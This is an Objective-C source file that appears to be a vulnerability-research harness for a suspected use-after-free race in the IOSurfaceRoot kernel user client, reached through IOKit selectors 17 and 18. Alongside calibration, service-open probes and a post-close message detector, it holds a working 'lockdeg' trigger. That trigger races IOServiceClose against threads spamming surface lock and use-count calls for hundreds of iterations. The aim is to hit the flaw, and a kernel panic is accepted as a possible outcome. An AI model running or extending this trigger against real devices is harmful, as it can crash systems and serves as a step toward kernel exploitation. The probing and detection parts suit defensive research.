#import <Foundation/Foundation.h>
#import <IOKit/IOKitLib.h>

#include <mach/mach.h>
#include <pthread.h>
#include <dlfcn.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>
#include <stdarg.h>
#include <sys/time.h>

#import "uaf_trigger.h"

#pragma mark - logging

static FILE *gLog = NULL;
static FILE *gLast = NULL;

static NSString *UAFDocsDir(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return docs.firstObject ?: NSTemporaryDirectory();
}

static void uafOpenLogs(void) {
    NSString *dir = UAFDocsDir();
    NSString *logPath = [dir stringByAppendingPathComponent:@"uaf.log"];
    NSString *lastPath = [dir stringByAppendingPathComponent:@"uaf_last.txt"];
    if (!gLog) gLog = fopen(logPath.UTF8String, "a");
    if (!gLast) gLast = fopen(lastPath.UTF8String, "w");
}

static void uafCloseLogs(void) {
    if (gLog) { fflush(gLog); fclose(gLog); gLog = NULL; }
    if (gLast) { fflush(gLast); fclose(gLast); gLast = NULL; }
}

static void ULog(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    struct timeval tv;
    gettimeofday(&tv, NULL);
    if (gLog) {
        fprintf(gLog, "[%ld.%03d] %s\n", (long)tv.tv_sec, (int)(tv.tv_usec / 1000), s.UTF8String);
        fflush(gLog);
    }
    NSLog(@"[uaf] %@", s);
}

// written and fsync'ed before the racy close; on panic the last line is the
// only reliable record of which iteration was in flight.
static void uafBreadcrumb(NSString *s) {
    if (!gLast) return;
    fprintf(gLast, "%s\n", s.UTF8String);
    fflush(gLast);
    fsync(fileno(gLast));
}

static const char *rcName(uint32_t v) {
    switch (v) {
        case 0:          return "SUCCESS";
        case 0xE00002BC: return "kIOReturnError";
        case 0xE00002BD: return "kIOReturnNoMemory";
        case 0xE00002C1: return "kIOReturnNotPrivileged";
        case 0xE00002C2: return "kIOReturnBadArgument";
        case 0xE00002C7: return "kIOReturnUnsupported";
        case 0xE00002C9: return "kIOReturnInternalError";
        case 0xE00002CC: return "kIOReturnNotOpen";
        case 0xE00002D6: return "kIOReturnOffline";
        case 0xE00002D8: return "kIOReturnNotAttached";
        case 0xE00002E2: return "kIOReturnNotPermitted";
        default:         return "?";
    }
}

#pragma mark - IOSurface dlsym

typedef struct __IOSurface *IOSurfaceRefC;
static IOSurfaceRefC (*pCreate)(CFDictionaryRef) = NULL;
static uint32_t (*pGetID)(IOSurfaceRefC) = NULL;
static kern_return_t (*pLock)(IOSurfaceRefC, uint32_t, uint32_t *) = NULL;
static kern_return_t (*pUnlock)(IOSurfaceRefC, uint32_t, uint32_t *) = NULL;
static void (*pInc)(IOSurfaceRefC) = NULL;
static void (*pDec)(IOSurfaceRefC) = NULL;

static void loadIOSurface(void) {
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/IOSurface.framework/IOSurface",
        "/System/Library/Frameworks/IOSurface.framework/IOSurface",
        NULL
    };
    void *h = NULL;
    for (int i = 0; paths[i] && !h; i++) h = dlopen(paths[i], RTLD_LAZY);
    if (!h) { ULog(@"dlopen IOSurface failed: %s", dlerror() ?: "?"); return; }
    pCreate = (void *)dlsym(h, "IOSurfaceCreate");
    pGetID  = (void *)dlsym(h, "IOSurfaceGetID");
    pLock   = (void *)dlsym(h, "IOSurfaceLock");
    pUnlock = (void *)dlsym(h, "IOSurfaceUnlock");
    pInc    = (void *)dlsym(h, "IOSurfaceIncrementUseCount");
    pDec    = (void *)dlsym(h, "IOSurfaceDecrementUseCount");
    ULog(@"IOSurface syms create=%d getID=%d lock=%d unlock=%d inc=%d dec=%d",
         pCreate != NULL, pGetID != NULL, pLock != NULL, pUnlock != NULL,
         pInc != NULL, pDec != NULL);
}

static IOSurfaceRefC mkSurface(void) {
    if (!pCreate) return NULL;
    int w = 64, h = 4, bpe = 4, pf = 0x42475241;
    CFNumberRef W = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef H = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef B = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
    CFNumberRef P = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    const void *vk[4] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
                          CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfacePixelFormat") };
    const void *vv[4] = { W, H, B, P };
    CFDictionaryRef d = CFDictionaryCreate(NULL, vk, vv, 4,
                                           &kCFTypeDictionaryKeyCallBacks,
                                           &kCFTypeDictionaryValueCallBacks);
    IOSurfaceRefC s = pCreate(d);
    CFRelease(d); CFRelease(W); CFRelease(H); CFRelease(B); CFRelease(P);
    return s;
}

#pragma mark - AVD-style selector 17

static io_service_t gSvc = 0;

static int openSurfaceRoot(io_connect_t *out) {
    if (!gSvc) {
        const char *cand[] = { "IOSurfaceRoot", "IOCoreSurfaceRoot", "IOSurface", NULL };
        for (int i = 0; cand[i] && !gSvc; i++) {
            CFMutableDictionaryRef m = IOServiceMatching(cand[i]);
            if (!m) continue;
            io_iterator_t it = 0;
            if (IOServiceGetMatchingServices(kIOMainPortDefault, m, &it) != KERN_SUCCESS || !it)
                continue;
            io_object_t o, first = 0;
            while ((o = IOIteratorNext(it))) {
                if (!first) first = o; else IOObjectRelease(o);
            }
            IOObjectRelease(it);
            if (!first) continue;
            io_connect_t probe = 0;
            if (IOServiceOpen(first, mach_task_self(), 0, &probe) == KERN_SUCCESS) {
                IOServiceClose(probe);
                gSvc = first;
                ULog(@"service %s found (0x%x)", cand[i], gSvc);
            } else {
                IOObjectRelease(first);
            }
        }
    }
    if (!gSvc) return KERN_FAILURE;
    return IOServiceOpen(gSvc, mach_task_self(), 0, out);
}

// shape 0 = sync (control), 1 = async refCnt=1 ref!=0, 2 = async refCnt=1 ref=0,
// 3 = async refCnt=0. Only async fills args->reference (args+0x10), which the
// selector 17 wrapper requires; sync always returns kIOReturnBadArgument.
static kern_return_t callSel17(io_connect_t c, int shape, mach_port_t wp) {
    uint64_t in[3] = { 1, 2, 3 };
    uint64_t ref = 0x1122334455667788ull;
    uint64_t zero = 0;
    uint32_t soc = 0;
    switch (shape) {
        case 0:
            return IOConnectCallMethod(c, 17, NULL, 0, in, sizeof(in),
                                       NULL, NULL, NULL, NULL);
        case 1:
            return IOConnectCallAsyncMethod(c, 17, wp, &ref, 1,
                                            NULL, 0, in, sizeof(in),
                                            NULL, &soc, NULL, NULL);
        case 2:
            return IOConnectCallAsyncMethod(c, 17, wp, &zero, 1,
                                            NULL, 0, in, sizeof(in),
                                            NULL, &soc, NULL, NULL);
        case 3:
            return IOConnectCallAsyncMethod(c, 17, wp, NULL, 0,
                                            NULL, 0, in, sizeof(in),
                                            NULL, &soc, NULL, NULL);
    }
    return KERN_FAILURE;
}

static mach_port_t newWakePort(void) {
    mach_port_t p = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    return p;
}

static void dropPort(mach_port_t p) {
    if (p) mach_port_mod_refs(mach_task_self(), p, MACH_PORT_RIGHT_RECEIVE, -1);
}

static int calibrate(void) {
    int best = -1;
    for (int shape = 0; shape < 4; shape++) {
        io_connect_t c = 0;
        mach_port_t wp = newWakePort();
        if (openSurfaceRoot(&c) != KERN_SUCCESS) {
            ULog(@"calib: IOServiceOpen failed (sandbox?)");
            dropPort(wp);
            return -1;
        }
        kern_return_t r = callSel17(c, shape, wp);
        ULog(@"calib sel17 shape=%d -> 0x%x %s", shape, (uint32_t)r, rcName((uint32_t)r));
        if (r == KERN_SUCCESS && best < 0) best = shape;
        IOServiceClose(c);
        dropPort(wp);
    }
    ULog(@"calib result: shape=%d", best);
    return best;
}

#pragma mark - lockdeg trigger

static volatile int gRun = 0;

static void *lockSpam(void *arg) {
    IOSurfaceRefC s = (IOSurfaceRefC)arg;
    uint32_t seed = 0;
    while (gRun) {
        if (pLock)   pLock(s, 0, &seed);
        if (pUnlock) pUnlock(s, 0, &seed);
    }
    return NULL;
}

static void *ucSpam(void *arg) {
    IOSurfaceRefC s = (IOSurfaceRefC)arg;
    while (gRun) {
        if (pInc) pInc(s);
        if (pDec) pDec(s);
    }
    return NULL;
}

// Receive up to max_msgs notification messages from the wake port.
// Returns the number of messages received; fills `first` with the first 4 words.
static int drainPort(mach_port_t wp, int timeout_ms, uint64_t *first, int max_msgs) {
    uint8_t buf[512];
    int n = 0;
    if (first) first[0] = first[1] = first[2] = first[3] = 0;
    while (n < max_msgs) {
        memset(buf, 0, sizeof(buf));
        mach_msg_header_t *h = (mach_msg_header_t *)buf;
        mach_msg_return_t mr = mach_msg(h, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                                        (mach_msg_size_t)sizeof(buf), wp,
                                        (mach_msg_timeout_t)timeout_ms, MACH_PORT_NULL);
        if (mr != MACH_MSG_SUCCESS) {
            if (mr == MACH_RCV_TOO_LARGE) {
                ULog(@"wake port: MACH_RCV_TOO_LARGE (msg size %u)", h->msgh_size);
            }
            break;
        }
        if (n == 0 && first) {
            memcpy(first, buf, 32);
        }
        n++;
        timeout_ms = 0;  // drain the rest without blocking
    }
    return n;
}

// 27.0.1 state machine: 17 (register) -> 17 (dup) -> 18 (deregister) -> 17
// (re-register). On 27.2 step 4 returns kIOReturnNotAttached (0xE00002D8);
// on 27.0.1 it returns SUCCESS (missing sticky flag).
static void stateMachineTest(void) {
    io_connect_t c = 0;
    mach_port_t wp = newWakePort();
    if (openSurfaceRoot(&c) != KERN_SUCCESS) {
        ULog(@"state: open failed");
        dropPort(wp);
        return;
    }
    kern_return_t r1 = callSel17(c, 1, wp);
    kern_return_t r2 = callSel17(c, 1, wp);
    kern_return_t r3 = IOConnectCallMethod(c, 18, NULL, 0, (uint64_t[]){1, 2, 3}, 24,
                                           NULL, NULL, NULL, NULL);
    kern_return_t r4 = callSel17(c, 1, wp);
    ULog(@"state 17=%#x %s | 17dup=%#x %s | 18=%#x %s | 17again=%#x %s",
         (uint32_t)r1, rcName((uint32_t)r1),
         (uint32_t)r2, rcName((uint32_t)r2),
         (uint32_t)r3, rcName((uint32_t)r3),
         (uint32_t)r4, rcName((uint32_t)r4));
    uafBreadcrumb([NSString stringWithFormat:
                   @"state 17=%#x 17dup=%#x 18=%#x 17again=%#x",
                   (uint32_t)r1, (uint32_t)r2, (uint32_t)r3, (uint32_t)r4]);
    IOServiceClose(c);
    dropPort(wp);
}

// One-shot: does use-count churn actually deliver async notifications to the
// wake port? If this returns 0 with inc/dec found, the registered async
// reference is not reachable from IOSurfaceLock/IncrementUseCount and the
// whole delivery-triggered race needs a different knob.
static int deliveryProbe(void) {
    io_connect_t c = 0;
    mach_port_t wp = newWakePort();
    if (openSurfaceRoot(&c) != KERN_SUCCESS) {
        ULog(@"delivery: open failed");
        dropPort(wp);
        return -1;
    }
    kern_return_t r = callSel17(c, 1, wp);
    if (r != KERN_SUCCESS) {
        ULog(@"delivery: sel17 -> 0x%x", (uint32_t)r);
        IOServiceClose(c);
        dropPort(wp);
        return -1;
    }
    IOSurfaceRefC s = mkSurface();
    if (!s) {
        ULog(@"delivery: surface create failed");
        IOServiceClose(c);
        dropPort(wp);
        return -1;
    }
    int total = 0;
    for (int i = 0; i < 4; i++) {
        if (pInc) pInc(s);
        usleep(2000);
        total += drainPort(wp, 1, NULL, 32);
        if (pDec) pDec(s);
        usleep(2000);
        total += drainPort(wp, 1, NULL, 32);
    }
    ULog(@"delivery probe: inc=%d dec=%d msgs=%d", pInc != NULL, pDec != NULL, total);
    CFRelease(s);
    IOServiceClose(c);
    dropPort(wp);
    return total;
}

// Zero-risk service accessibility probe: IOServiceOpen/Close only, no methods.
// The scaler is the control (known openable in this environment).
static int runOpenProbe(void) {
    const char *names[] = {
        "AppleM2ScalerCSCDriver",
        "AppleAVD",
        "AppleAVE2",
        "IOAVD",
        "AppleAVDUserClient",
        NULL
    };
    for (int n = 0; names[n]; n++) {
        CFMutableDictionaryRef m = IOServiceMatching(names[n]);
        if (!m) {
            ULog(@"open probe: IOServiceMatching(%s) -> NULL", names[n]);
            continue;
        }
        io_iterator_t it = 0;
        kern_return_t kr = IOServiceGetMatchingServices(kIOMainPortDefault, m, &it);
        if (kr != KERN_SUCCESS || !it) {
            ULog(@"open probe: %s no match (kr=%#x)", names[n], (uint32_t)kr);
            continue;
        }
        io_object_t first = 0, o;
        int count = 0;
        while ((o = IOIteratorNext(it))) {
            if (!first) first = o; else IOObjectRelease(o);
            count++;
        }
        IOObjectRelease(it);
        if (!first) {
            ULog(@"open probe: %s instances=0", names[n]);
            continue;
        }
        ULog(@"open probe: %s instances=%d", names[n], count);
        for (uint32_t type = 0; type < 4; type++) {
            io_connect_t conn = 0;
            kern_return_t r = IOServiceOpen(first, mach_task_self(), type, &conn);
            ULog(@"  open %s type=%u -> %#x %s", names[n], type, (uint32_t)r,
                 rcName((uint32_t)r));
            if (r == KERN_SUCCESS) IOServiceClose(conn);
        }
        IOObjectRelease(first);
        uafBreadcrumb([NSString stringWithFormat:@"open probe %s done", names[n]]);
    }
    return 0;
}

// Silent-UAF detector for no-MTE devices.
// A live async registration owns a send right to the wake port. On a clean
// teardown that reference is released, so no message can arrive after
// IOServiceClose. If the teardown race leaves a stale registry node, the
// kernel's notify delivery keeps signalling the old port -> post-close
// messages. This is observable without MTE and without panicking.
static int runDetect(int shape, int iters) {
    int anomalies = 0;
    int useUC = (pInc != NULL && pDec != NULL);
    ULog(@"detect: %d iterations, trigger=%s", iters,
         useUC ? "2x lock + 2x usecount" : "4x lock (no usecount syms)");
    for (int iter = 0; iter < iters; iter++) {
        io_connect_t c = 0;
        mach_port_t wp = newWakePort();
        if (openSurfaceRoot(&c) != KERN_SUCCESS) {
            ULog(@"detect %d: open failed", iter);
            dropPort(wp);
            return -2;
        }
        kern_return_t r = callSel17(c, shape, wp);
        if (r != KERN_SUCCESS) {
            ULog(@"detect %d: sel17 -> 0x%x %s", iter, (uint32_t)r, rcName((uint32_t)r));
            IOServiceClose(c);
            dropPort(wp);
            return -3;
        }
        IOSurfaceRefC s = mkSurface();
        if (!s) {
            ULog(@"detect %d: IOSurfaceCreate failed", iter);
            IOServiceClose(c);
            dropPort(wp);
            return -4;
        }

        pthread_t th[4];
        int nthreads = 0;
        gRun = 1;
        for (int i = 0; i < 4; i++) {
            void *(*fn)(void *) = (useUC && i >= 2) ? ucSpam : lockSpam;
            if (pthread_create(&th[nthreads], NULL, fn, s) == 0) nthreads++;
        }

        int delay = 200 + (iter % 40) * 25;
        usleep(delay);

        uint64_t preFirst[4] = {0};
        int pre = drainPort(wp, 0, preFirst, 32);

        uafBreadcrumb([NSString stringWithFormat:
                       @"detect %d begin (delay %d premsgs %d)", iter, delay, pre]);
        IOServiceClose(c);

        usleep(300);
        uint64_t postFirst[4] = {0};
        int post = drainPort(wp, 1, postFirst, 32);

        gRun = 0;
        for (int i = 0; i < nthreads; i++) pthread_join(th[i], NULL);
        CFRelease(s);
        dropPort(wp);

        uafBreadcrumb([NSString stringWithFormat:@"detect %d end postmsgs %d", iter, post]);
        if (post > 0) {
            anomalies++;
            ULog(@"ANOMALY iter %d: post-close messages=%d words=%#llx %#llx %#llx %#llx (pre=%d)",
                 iter, post,
                 (unsigned long long)postFirst[0], (unsigned long long)postFirst[1],
                 (unsigned long long)postFirst[2], (unsigned long long)postFirst[3], pre);
        } else if ((iter % 20) == 0) {
            ULog(@"detect %d: pre=%d post=0", iter, pre);
        }
    }
    ULog(@"detect done: iterations=%d anomalies=%d", iters, anomalies);
    return anomalies > 0 ? anomalies : 0;
}

static int runLockdeg(int shape, int iters, int useThreads) {
    for (int iter = 0; iter < iters; iter++) {
        io_connect_t c = 0;
        mach_port_t wp = newWakePort();
        if (openSurfaceRoot(&c) != KERN_SUCCESS) {
            ULog(@"iter %d: IOServiceOpen failed", iter);
            dropPort(wp);
            return -2;
        }

        kern_return_t r = callSel17(c, shape, wp);
        if (r != KERN_SUCCESS) {
            ULog(@"iter %d: sel17 -> 0x%x %s (shape %d)", iter, (uint32_t)r,
                 rcName((uint32_t)r), shape);
            IOServiceClose(c);
            dropPort(wp);
            return -3;
        }

        IOSurfaceRefC s = mkSurface();
        if (!s) {
            ULog(@"iter %d: IOSurfaceCreate failed", iter);
            IOServiceClose(c);
            dropPort(wp);
            return -4;
        }

        pthread_t th[4];
        int nthreads = 0;
        gRun = 1;
        if (useThreads) {
            for (int i = 0; i < 4; i++) {
                if (pthread_create(&th[nthreads], NULL, lockSpam, s) == 0) nthreads++;
            }
        }

        int delay = 200 + (iter % 40) * 25;
        usleep(delay);

        uafBreadcrumb([NSString stringWithFormat:@"iter %d begin (shape %d delay %d threads %d)",
                       iter, shape, delay, nthreads]);
        IOServiceClose(c);   // race point: teardown walks the notify registry
        usleep(300);

        gRun = 0;
        for (int i = 0; i < nthreads; i++) pthread_join(th[i], NULL);

        CFRelease(s);
        dropPort(wp);

        uafBreadcrumb([NSString stringWithFormat:@"iter %d end", iter]);
        if ((iter % 10) == 0) ULog(@"lockdeg iter %d/%d done", iter, iters);
    }
    return 0;
}

#pragma mark - entry

int run_uaf_probe(int mode) {
    @autoreleasepool {
        uafOpenLogs();
        ULog(@"=== run_uaf_probe(%d) start ===", mode);
        loadIOSurface();

        int rc = 0;
        if (mode == 0) {
            int shape = calibrate();
            rc = shape >= 0 ? shape : -1;
        } else if (mode == 4) {
            rc = runOpenProbe();
        } else if (mode == 3) {
            // deterministic state-machine check + silent-UAF detector
            stateMachineTest();
            int shape = calibrate();
            if (shape < 0) {
                ULog(@"no working selector 17 shape; abort detect");
                rc = -10;
            } else {
                int dm = deliveryProbe();
                uafBreadcrumb([NSString stringWithFormat:@"delivery probe msgs %d", dm]);
                uafBreadcrumb(@"detect loop start");
                rc = runDetect(shape, 200);
                uafBreadcrumb(@"detect loop end");
            }
        } else {
            int shape = calibrate();
            if (shape < 0) {
                ULog(@"no working selector 17 shape; abort");
                rc = -10;
            } else if (mode == 2) {
                rc = runLockdeg(shape, 1, 1);
            } else {
                uafBreadcrumb(@"lockdeg loop start");
                rc = runLockdeg(shape, 200, 1);
                uafBreadcrumb(@"lockdeg loop end");
            }
        }

        ULog(@"=== run_uaf_probe(%d) done rc=%d ===", mode, rc);
        uafCloseLogs();
        return rc;
    }
}
